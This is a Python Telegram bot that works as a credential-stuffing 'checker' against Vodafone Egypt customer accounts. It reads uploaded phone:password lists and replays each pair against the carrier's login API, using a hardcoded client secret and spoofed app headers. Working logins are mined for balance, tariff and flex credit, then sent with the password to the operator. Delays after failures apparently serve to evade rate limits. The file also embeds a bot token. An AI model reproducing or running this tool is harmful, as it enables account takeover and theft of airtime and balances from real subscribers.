import asyncio
import csv
import io
import json
import os
import re
import socket
import threading
import time
from collections import deque
from datetime import datetime

import requests
import urllib3
import jwt
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.constants import ParseMode
from telegram.ext import (
    Application, CommandHandler, ConversationHandler, MessageHandler,
    CallbackQueryHandler, ContextTypes, filters
)

# ==================== إجبار IPv4 ====================
urllib3.util.connection.allowed_gai_family = lambda: socket.AF_INET
urllib3.disable_warnings()

# ==================== الإعدادات ====================
BOT_TOKEN = "9248239737:AAGeSdCPulY5HwdSw1aMDDVWx14uIqaToEA"

WAIT_AFTER_FAIL = 30
PER_MESSAGE = 5
REQUEST_TIMEOUT = 25
MAX_LOG_LINES = 12

ADMIN_IDS = [9208427885]
ALLOWED_USERS = [9208427885]
ALLOWED_FILE = "allowed_users.json"
PROGRESS_FILE = "scan_progress.json"
SUCCESS_FILE = "success_accounts.json"

LOGIN_URL = "https://mobile.vodafone.com.eg/auth/realms/vf-realm/protocol/openid-connect/token"
USAGE_URL_TEMPLATE = (
    "https://web.vodafone.com.eg/services/dxl/usage/"
    "usageConsumptionReport?bucket.product.publicIdentifier={msisdn}&@type=aggregated"
)

DEVICE_ID = "7542adb4386b7f88"

LOGIN_HEADERS = {
    "User-Agent": "okhttp/4.12.0",
    "Accept": "application/json, text/plain, */*",
    "silentLogin": "true",
    "clientId": "AnaVodafoneAndroid",
    "Accept-Language": "ar",
    "x-agent-device": "Samsung SM-A165F",
    "x-agent-build": "1139",
    "device-id": DEVICE_ID,
}

LOGIN_PAYLOAD_TEMPLATE = {
    "grant_type": "password",
    "client_secret": "dca0pbLUWXVhXR266Gw1iT5rqwvvJQoN",
    "client_id": "AnaVF",
}

USAGE_HEADERS_TEMPLATE = {
    'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
    'Accept': "application/json",
    'Accept-Language': "AR",
    'Content-Type': "application/json",
    'clientId': "WebsiteConsumer",
    'Referer': "https://web.vodafone.com.eg/spa/flexHome",
}

# ==================== المتغيرات العامة ====================
ACTIVE_JOBS = {}
ASK_FILE = 0

# ==================== أدوات ====================
def interruptible_sleep(seconds, stop_event, step=0.1):
    elapsed = 0.0
    while elapsed < seconds:
        if stop_event and stop_event.is_set():
            return False
        time.sleep(min(step, seconds - elapsed))
        elapsed += step
    return True


def parse_accounts_file(text):
    accounts = []
    seen = set()
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#"):
            continue
        phone, password = "", ""
        if ":" in line:
            phone, password = line.split(":", 1)
        elif "," in line:
            row = next(csv.reader([line]), [])
            if len(row) >= 2:
                phone, password = row[0], row[1]
        else:
            parts = line.split(None, 1)
            if len(parts) == 2:
                phone, password = parts
        phone = re.sub(r"\D", "", phone.strip())
        password = password.strip()
        if phone and password:
            key = (phone, password)
            if key not in seen:
                seen.add(key)
                accounts.append(key)
    return accounts


# ==================== الصلاحيات ====================
def load_allowed():
    global ALLOWED_USERS
    try:
        with open(ALLOWED_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if isinstance(data, list):
            merged = {int(x) for x in ALLOWED_USERS} | {int(x) for x in data}
            ALLOWED_USERS = sorted(merged)
    except FileNotFoundError:
        save_allowed()
    except Exception as e:
        print("load allowed err:", e)


def save_allowed():
    try:
        with open(ALLOWED_FILE, "w", encoding="utf-8") as f:
            json.dump(ALLOWED_USERS, f, ensure_ascii=False, indent=2)
    except Exception as e:
        print("save allowed err:", e)


def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS


def can_use(uid: int) -> bool:
    return is_admin(uid) or uid in ALLOWED_USERS


# ==================== حفظ/تحميل التقدم ====================
def save_progress(accounts, success, fail, processed):
    try:
        with open(PROGRESS_FILE, "w", encoding="utf-8") as f:
            json.dump({
                'accounts': accounts,
                'success': success,
                'fail': fail,
                'processed': processed,
                'total': len(accounts),
                'timestamp': datetime.now().isoformat(),
            }, f, ensure_ascii=False, indent=2)
    except Exception as e:
        print("save progress err:", e)


def load_progress():
    try:
        with open(PROGRESS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        if data.get('accounts') and data.get('processed', 0) < len(data['accounts']):
            return data
    except FileNotFoundError:
        return None
    except Exception as e:
        print("load progress err:", e)
    return None


def clear_progress():
    try:
        if os.path.exists(PROGRESS_FILE):
            os.remove(PROGRESS_FILE)
    except Exception as e:
        print("clear progress err:", e)


# ==================== شاشة الفحص الحية ====================
class LiveView:
    def __init__(self, message, loop, max_lines=MAX_LOG_LINES):
        self.message = message
        self.loop = loop
        self.header = ""
        self.status = ""
        self.current = ""
        self.lines = deque(maxlen=max_lines)
        self.lock = threading.Lock()
        self._dirty = True
        self._final_state = None
        self._task = None
        self._last_text = None

    def set_header(self, text):
        with self.lock:
            self.header = text
            self._dirty = True

    def set_status(self, text):
        with self.lock:
            self.status = text
            self._dirty = True

    def set_current(self, text):
        with self.lock:
            self.current = text
            self._dirty = True

    def log(self, text):
        with self.lock:
            self.lines.append(text)
            self._dirty = True

    def _render(self):
        with self.lock:
            parts = []
            if self.header:
                parts.append(self.header)
            if self.status:
                parts.append(self.status)
            if self.current:
                parts.append(self.current)
            if self.lines:
                parts.append("📜 *آخر العمليات:*\n" + "\n".join(self.lines))
            rendered = "\n\n".join(parts)
            return rendered[-3950:] if len(rendered) > 3950 else rendered

    def start(self):
        self._task = asyncio.run_coroutine_threadsafe(self._loop(), self.loop)

    def finalize(self, state):
        with self.lock:
            self._final_state = state
            self._dirty = True

    async def _loop(self):
        while True:
            await asyncio.sleep(0.8)
            with self.lock:
                dirty = self._dirty
                final_state = self._final_state
                self._dirty = False

            if not dirty and final_state is None:
                continue

            text = self._render()
            if text == self._last_text and final_state is None:
                continue
            self._last_text = text

            try:
                kb = None if final_state is not None else build_stop_keyboard()
                await self.message.edit_text(
                    text, parse_mode=ParseMode.MARKDOWN, reply_markup=kb
                )
            except Exception as e:
                if "Message is not modified" not in str(e):
                    print("edit err:", e)

            if final_state is not None:
                return


# ==================== تسجيل الدخول ====================
def try_login(phone, password):
    session = requests.Session()
    session.verify = False
    payload = dict(LOGIN_PAYLOAD_TEMPLATE)
    payload["username"] = phone
    payload["password"] = password
    headers = LOGIN_HEADERS.copy()
    headers["msisdn"] = phone

    try:
        resp = session.post(
            LOGIN_URL, data=payload, headers=headers, timeout=REQUEST_TIMEOUT
        )
        if resp.status_code == 200:
            data = resp.json()
            token = data.get("access_token")
            if token:
                return True, token, "OK"
            return False, None, "NO_TOKEN"
        if resp.status_code in (400, 401):
            return False, None, f"AUTH_{resp.status_code}"
        if resp.status_code == 429:
            return False, None, "RATE_LIMIT"
        return False, None, f"HTTP_{resp.status_code}"
    except requests.Timeout:
        return False, None, "TIMEOUT"
    except Exception as exc:
        return False, None, type(exc).__name__
    finally:
        session.close()


# ==================== معرفة النظام والفليكس والرصيد ====================
def get_system_info(token, msisdn):
    url = USAGE_URL_TEMPLATE.format(msisdn=msisdn)
    headers = dict(USAGE_HEADERS_TEMPLATE)
    headers['msisdn'] = msisdn
    headers['Authorization'] = f"Bearer {token}"

    try:
        session = requests.Session()
        session.verify = False
        r = session.get(url, headers=headers, timeout=15)
        session.close()
        if r.status_code != 200:
            return None
        data = r.json()
    except Exception:
        return None

    service_class = "غير محدد"
    if isinstance(data, list):
        for item in data:
            if item.get('@type') == 'Tariff' and 'name' in item:
                service_class = item.get('name', 'غير محدد')
                break
            if 'subscriptions' in item:
                for sub in item['subscriptions']:
                    if sub.get('productType') == 'ServiceClass':
                        service_class = sub.get('name', 'غير محدد')
                        break

    if service_class == "غير محدد":
        try:
            decoded = jwt.decode(token, options={"verify_signature": False})
            token_service = decoded.get('userInfo', {}).get('serviceClassName', '')
            if token_service:
                service_class = token_service
        except Exception:
            pass

    info = {
        'service_class': service_class,
        'current_balance': "0.00 جنيه",
        'remaining_flex': "0 FLEX",
        'renewal_date': "غير معروف",
    }

    if isinstance(data, list):
        for item in data:
            item_type = item.get('@type', '')
            if item_type == 'Tariff':
                if 'bucket' in item and isinstance(item['bucket'], list):
                    for bucket in item['bucket']:
                        for balance in bucket.get('bucketBalance', []) or []:
                            if 'remainingValue' in balance:
                                amount = balance['remainingValue'].get('amount', 0)
                                units = balance['remainingValue'].get('units', '')
                                if units == 'LE':
                                    info['current_balance'] = f"{amount} جنيه"
            elif item_type == 'FLEX':
                if 'bucket' in item and isinstance(item['bucket'], list):
                    for bucket in item['bucket']:
                        if bucket.get('usageType') == 'flex':
                            for balance in bucket.get('bucketBalance', []) or []:
                                if 'remainingValue' in balance:
                                    amount = balance['remainingValue'].get('amount', 0)
                                    info['remaining_flex'] = f"{amount} FLEX"
                                    if 'validFor' in balance and 'endDateTime' in balance['validFor']:
                                        try:
                                            dt = datetime.fromisoformat(
                                                balance['validFor']['endDateTime'].replace('Z', '+00:00')
                                            )
                                            info['renewal_date'] = dt.strftime("%Y-%m-%d %H:%M:%S")
                                        except Exception:
                                            pass
    return info


# ==================== فحص حساب واحد ====================
def check_account(msisdn, password, stop_event):
    if stop_event.is_set():
        return {'ok': False, 'msisdn': msisdn, 'password': password,
                'token': None, 'info': None, 'error': 'stopped'}

    ok, token, reason = try_login(msisdn, password)
    if not ok:
        return {'ok': False, 'msisdn': msisdn, 'password': password,
                'token': None, 'info': None, 'error': reason}

    info = get_system_info(token, msisdn)
    return {'ok': True, 'msisdn': msisdn, 'password': password,
            'token': token, 'info': info, 'error': None}


# ==================== محرك الفحص ====================
def run_scanner(accounts, view: LiveView, stop_event, results_out,
                loop, bot, chat_id,
                start_from=0, existing_success=None, existing_fail=None):
    total = len(accounts)
    success = list(existing_success or [])
    fail = list(existing_fail or [])
    processed = start_from
    started_at = time.time()

    def build_header():
        done = processed
        left = total - done
        elapsed = int(time.time() - started_at)
        return (
            f"⚙️ *شاشة الإعداد والفحص*\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📋 الإجمالي: `{total}`\n"
            f"✅ النجاح: `{len(success)}`  |  ❌ الفشل: `{len(fail)}`\n"
            f"📍 تم فحص: `{done}`  |  ⏳ المتبقي: `{left}`\n"
            f"⏱️ المنقضي: `{elapsed//3600}h {(elapsed%3600)//60}m`\n"
            f"⚙️ الإعدادات: فشل ← `{WAIT_AFTER_FAIL}s` | نجاح ← `فورًا`"
        )

    def build_status():
        done = processed
        pct = int((done / total) * 100) if total else 0
        bar_len = 20
        filled = int(bar_len * done / total) if total else 0
        bar = "█" * filled + "░" * (bar_len - filled)
        return f"`{bar}` {pct}%"

    view.set_header(build_header())
    view.set_status(build_status())
    view.set_current("⏳ جاري البدء...")

    for idx in range(start_from, total):
        if stop_event.is_set():
            view.log("🛑 تم الإيقاف")
            break

        msisdn, password = accounts[idx]
        processed = idx + 1

        view.set_current(
            f"🔎 *الحساب الحالي:* #{processed}/{total}\n"
            f"📱 `{msisdn}`"
        )

        res = check_account(msisdn, password, stop_event)

        if res['ok']:
            info = res['info'] or {}
            rec = {
                'msisdn': msisdn,
                'password': password,
                'service_class': info.get('service_class', 'غير محدد'),
                'balance': info.get('current_balance', '0.00 جنيه'),
                'flex': info.get('remaining_flex', '0 FLEX'),
                'renewal': info.get('renewal_date', 'غير معروف'),
            }
            success.append(rec)
            view.log(f"✅ [{processed}] `{msisdn}`")
            
            # إرسال فوري للحساب الناجح بكل بياناته
            msg = (
                f"🎉 *حساب ناجح جديد!*\n"
                f"━━━━━━━━━━━━━━\n"
                f"📱 *الرقم:* `{rec['msisdn']}`\n"
                f"🔑 *كلمة السر:* `{rec['password']}`\n"
                f"📌 *النظام:* {rec['service_class']}\n"
                f"💰 *الرصيد:* {rec['balance']}\n"
                f"🎁 *الفليكسات المتبقية:* {rec['flex']}\n"
                f"📅 *التجديد:* {rec['renewal']}"
            )
            asyncio.run_coroutine_threadsafe(
                bot.send_message(chat_id=chat_id, text=msg, parse_mode=ParseMode.MARKDOWN),
                loop
            )
        else:
            fail.append({'msisdn': msisdn, 'password': password})
            view.log(f"❌ [{processed}] `{msisdn}` ({res['error']})")

        save_progress(accounts, success, fail, processed)
        view.set_header(build_header())
        view.set_status(build_status())

        if not res['ok']:
            view.set_current(
                f"⏳ *انتظار {WAIT_AFTER_FAIL} ثانية بعد الفشل...*\n"
                f"⏭️ التالي: #{processed + 1}/{total}"
            )
            if not interruptible_sleep(WAIT_AFTER_FAIL, stop_event):
                break

    results_out['success'] = success
    results_out['fail'] = fail
    results_out['total'] = total
    results_out['processed'] = processed

    view.set_current("")
    if stop_event.is_set():
        view.set_header(build_header())
        view.set_status("🛑 *تم الإيقاف*\n💾 التقدم محفوظ — استخدم /scan للاستكمال")
        view.finalize('stopped')
    else:
        view.set_header(build_header())
        view.set_status(f"✅ *انتهى الفحص*\n📊 ✅ {len(success)} | ❌ {len(fail)}")
        view.finalize('done')
        clear_progress()


# ==================== أوامر البوت ====================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not can_use(uid):
        await update.message.reply_text(
            f"❌ مش مسموحلك.\n🆔 ID بتاعك: `{uid}`", parse_mode=ParseMode.MARKDOWN
        )
        return
    await update.message.reply_text(
        "أهلاً 👋\n"
        "• /scan — فحص ملف حسابات / استكمال\n"
        "• /myid — عرض الـ ID\n"
        "• /adduser <id> — إضافة مستخدم (أدمن)\n"
        "• /deluser <id> — حذف مستخدم (أدمن)\n"
        "• /users — عرض المستخدمين (أدمن)"
    )


async def myid_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        f"🆔 ID بتاعك:\n`{update.effective_user.id}`", parse_mode=ParseMode.MARKDOWN
    )


async def adduser_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("❌ للأدمن بس.")
        return
    if not context.args:
        await update.message.reply_text("استخدم: `/adduser 123456789`", parse_mode=ParseMode.MARKDOWN)
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        await update.message.reply_text("❌ ID غير صالح.")
        return
    if uid in ALLOWED_USERS:
        await update.message.reply_text("⚠️ المستخدم موجود بالفعل.")
        return
    ALLOWED_USERS.append(uid)
    save_allowed()
    await update.message.reply_text(f"✅ تم إضافة `{uid}`", parse_mode=ParseMode.MARKDOWN)


async def deluser_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("❌ للأدمن بس.")
        return
    if not context.args:
        await update.message.reply_text("استخدم: `/deluser 123456789`", parse_mode=ParseMode.MARKDOWN)
        return
    try:
        uid = int(context.args[0])
    except ValueError:
        await update.message.reply_text("❌ ID غير صالح.")
        return
    if uid not in ALLOWED_USERS:
        await update.message.reply_text("⚠️ غير موجود.")
        return
    ALLOWED_USERS.remove(uid)
    save_allowed()
    await update.message.reply_text(f"✅ تم حذف `{uid}`", parse_mode=ParseMode.MARKDOWN)


async def users_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        await update.message.reply_text("❌ للأدمن بس.")
        return
    txt = "👥 *المستخدمين:*\n" + "\n".join(f"• `{u}`" for u in ALLOWED_USERS)
    await update.message.reply_text(txt, parse_mode=ParseMode.MARKDOWN)


# ==================== تدفق الفحص ====================
async def scan_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not can_use(update.effective_user.id):
        await update.message.reply_text("❌ مش مسموحلك.")
        return ConversationHandler.END

    # إيقاف أي عملية قديمة للمستخدم
    old_ev = ACTIVE_JOBS.get(update.effective_user.id)
    if old_ev:
        old_ev.set()

    progress = load_progress()
    if progress:
        done = progress['processed']
        total = progress['total']
        succ = len(progress.get('success', []))
        fl = len(progress.get('fail', []))
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("▶️ استكمال الفحص", callback_data="resume_scan")],
            [InlineKeyboardButton("🔄 بدء من جديد", callback_data="restart_scan")],
        ])
        await update.message.reply_text(
            f"📊 *فيه فحص متوقف!*\n"
            f"━━━━━━━━━━━━━━\n"
            f"📍 تم فحص: `{done}/{total}`\n"
            f"✅ نجاح: `{succ}` | ❌ فشل: `{fl}`\n"
            f"اختر الإجراء:",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=kb
        )
        return ConversationHandler.END

    await update.message.reply_text(
        "📂 ابعت ملف الحسابات (`.txt` أو `.csv`)\n"
        "كل سطر: `msisdn:password`\n"
        "أو /cancel للإلغاء.",
        parse_mode=ParseMode.MARKDOWN
    )
    return ASK_FILE


async def got_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = None
    if update.message.document:
        try:
            file = await update.message.document.get_file()
            raw = await file.download_as_bytearray()
            text = raw.decode("utf-8", errors="ignore")
        except Exception as e:
            await update.message.reply_text(f"❌ فشل قراءة الملف: {e}")
            return ConversationHandler.END
    elif update.message.text:
        text = update.message.text

    if not text:
        await update.message.reply_text("❌ مفيش محتوى.")
        return ConversationHandler.END

    accounts = parse_accounts_file(text)
    if not accounts:
        await update.message.reply_text("❌ الملف فاضي أو الصيغة غلط.")
        return ConversationHandler.END

    # شاشة الإعداد
    await update.message.reply_text(
        f"⚙️ *شاشة الإعداد*\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"📋 عدد الحسابات: `{len(accounts)}`\n"
        f"⏳ بعد الفشل: انتظار `{WAIT_AFTER_FAIL} ثانية`\n"
        f"⚡ بعد النجاح: انتقال `فوري`\n"
        f"🔁 كل حساب مرة واحدة فقط\n"
        f"📤 إرسال فوري لكل حساب ناجح\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"🚀 جاري البدء...",
        parse_mode=ParseMode.MARKDOWN
    )

    stop_event = threading.Event()
    ACTIVE_JOBS[update.effective_user.id] = stop_event
    context.user_data['stop_event'] = stop_event
    loop = asyncio.get_running_loop()

    msg = await update.message.reply_text(
        "🚀 جاري التجهيز...",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=build_stop_keyboard()
    )

    view = LiveView(msg, loop, max_lines=MAX_LOG_LINES)
    view.start()

    results_out = {}
    t = threading.Thread(
        target=run_scanner,
        args=(accounts, view, stop_event, results_out,
              loop, context.bot, update.effective_chat.id),
        daemon=True
    )
    t.start()

    asyncio.create_task(watch_and_send(update, context, t, results_out, stop_event))
    return ConversationHandler.END


async def resume_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer("جاري الاستكمال...")
    progress = load_progress()
    if not progress:
        await q.edit_message_text("❌ مفيش تقدم محفوظ.")
        return

    accounts = [tuple(x) for x in progress['accounts']]
    existing_success = progress.get('success', [])
    existing_fail = progress.get('fail', [])
    start_from = progress.get('processed', 0)

    stop_event = threading.Event()
    ACTIVE_JOBS[q.from_user.id] = stop_event
    context.user_data['stop_event'] = stop_event
    loop = asyncio.get_running_loop()

    msg = await context.bot.send_message(
        q.message.chat_id,
        f"▶️ *استكمال من #{start_from + 1}*\n🚀 جاري التجهيز...",
        parse_mode=ParseMode.MARKDOWN,
        reply_markup=build_stop_keyboard()
    )

    view = LiveView(msg, loop, max_lines=MAX_LOG_LINES)
    view.start()

    results_out = {}
    t = threading.Thread(
        target=run_scanner,
        args=(accounts, view, stop_event, results_out,
              loop, context.bot, q.message.chat_id,
              start_from, existing_success, existing_fail),
        daemon=True
    )
    t.start()

    asyncio.create_task(watch_and_send(update, context, t, results_out, stop_event))


async def restart_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer("جاري البدء من جديد...")
    clear_progress()
    await q.edit_message_text(
        "🔄 *تم مسح التقدم.*\n📌 استخدم /scan وابعت الملف من جديد.",
        parse_mode=ParseMode.MARKDOWN
    )


async def watch_and_send(update, context, thread, results_out, stop_event):
    while thread.is_alive():
        await asyncio.sleep(2)

    success = results_out.get('success', [])
    fail = results_out.get('fail', [])
    total = results_out.get('total', 0)
    processed = results_out.get('processed', 0)

    chat_id = update.effective_chat.id if update.effective_chat else (update.callback_query.message.chat_id if update.callback_query else None)
    if not chat_id:
        return

    summary = (
        f"📊 *ملخص الفحص*\n"
        f"━━━━━━━━━━━━━━\n"
        f"📋 الإجمالي: {total}\n"
        f"✅ نجاح: {len(success)}\n"
        f"❌ فشل: {len(fail)}\n"
        f"📍 تم فحص: {processed}\n"
        f"⏹️ الحالة: {'🛑 متوقف' if stop_event.is_set() else '✅ منتهي'}"
    )
    await context.bot.send_message(chat_id, summary, parse_mode=ParseMode.MARKDOWN)

    if success:
        try:
            with open(SUCCESS_FILE, "w", encoding="utf-8") as f:
                json.dump(success, f, ensure_ascii=False, indent=2)
            await context.bot.send_document(
                chat_id,
                open(SUCCESS_FILE, "rb"),
                caption=f"📁 ملف كامل بكل الحسابات الناجحة ({len(success)})"
            )
        except Exception as e:
            print("send json err:", e)


def build_stop_keyboard():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🛑 إيقاف الفحص", callback_data="stop_process")]
    ])


async def stop_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer("جاري الإيقاف...")
    ev = context.user_data.get('stop_event') or ACTIVE_JOBS.get(q.from_user.id)
    if ev:
        ev.set()
    try:
        await q.edit_message_reply_markup(reply_markup=None)
    except Exception:
        pass


async def cancel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("اتلغى.")
    return ConversationHandler.END


# ==================== التشغيل الرئيسي ====================
def main():
    load_allowed()
    app = Application.builder().token(BOT_TOKEN).build()

    conv = ConversationHandler(
        entry_points=[CommandHandler("scan", scan_cmd)],
        states={
            ASK_FILE: [
                MessageHandler(
                    (filters.Document.ALL | filters.TEXT) & ~filters.COMMAND,
                    got_file
                )
            ],
        },
        fallbacks=[CommandHandler("cancel", cancel_cmd)],
    )

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("myid", myid_cmd))
    app.add_handler(CommandHandler("adduser", adduser_cmd))
    app.add_handler(CommandHandler("deluser", deluser_cmd))
    app.add_handler(CommandHandler("users", users_cmd))
    app.add_handler(conv)
    app.add_handler(CallbackQueryHandler(stop_callback, pattern="^stop_process$"))
    app.add_handler(CallbackQueryHandler(resume_callback, pattern="^resume_scan$"))
    app.add_handler(CallbackQueryHandler(restart_callback, pattern="^restart_scan$"))

    print("🤖 بوت الفحص شغال...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
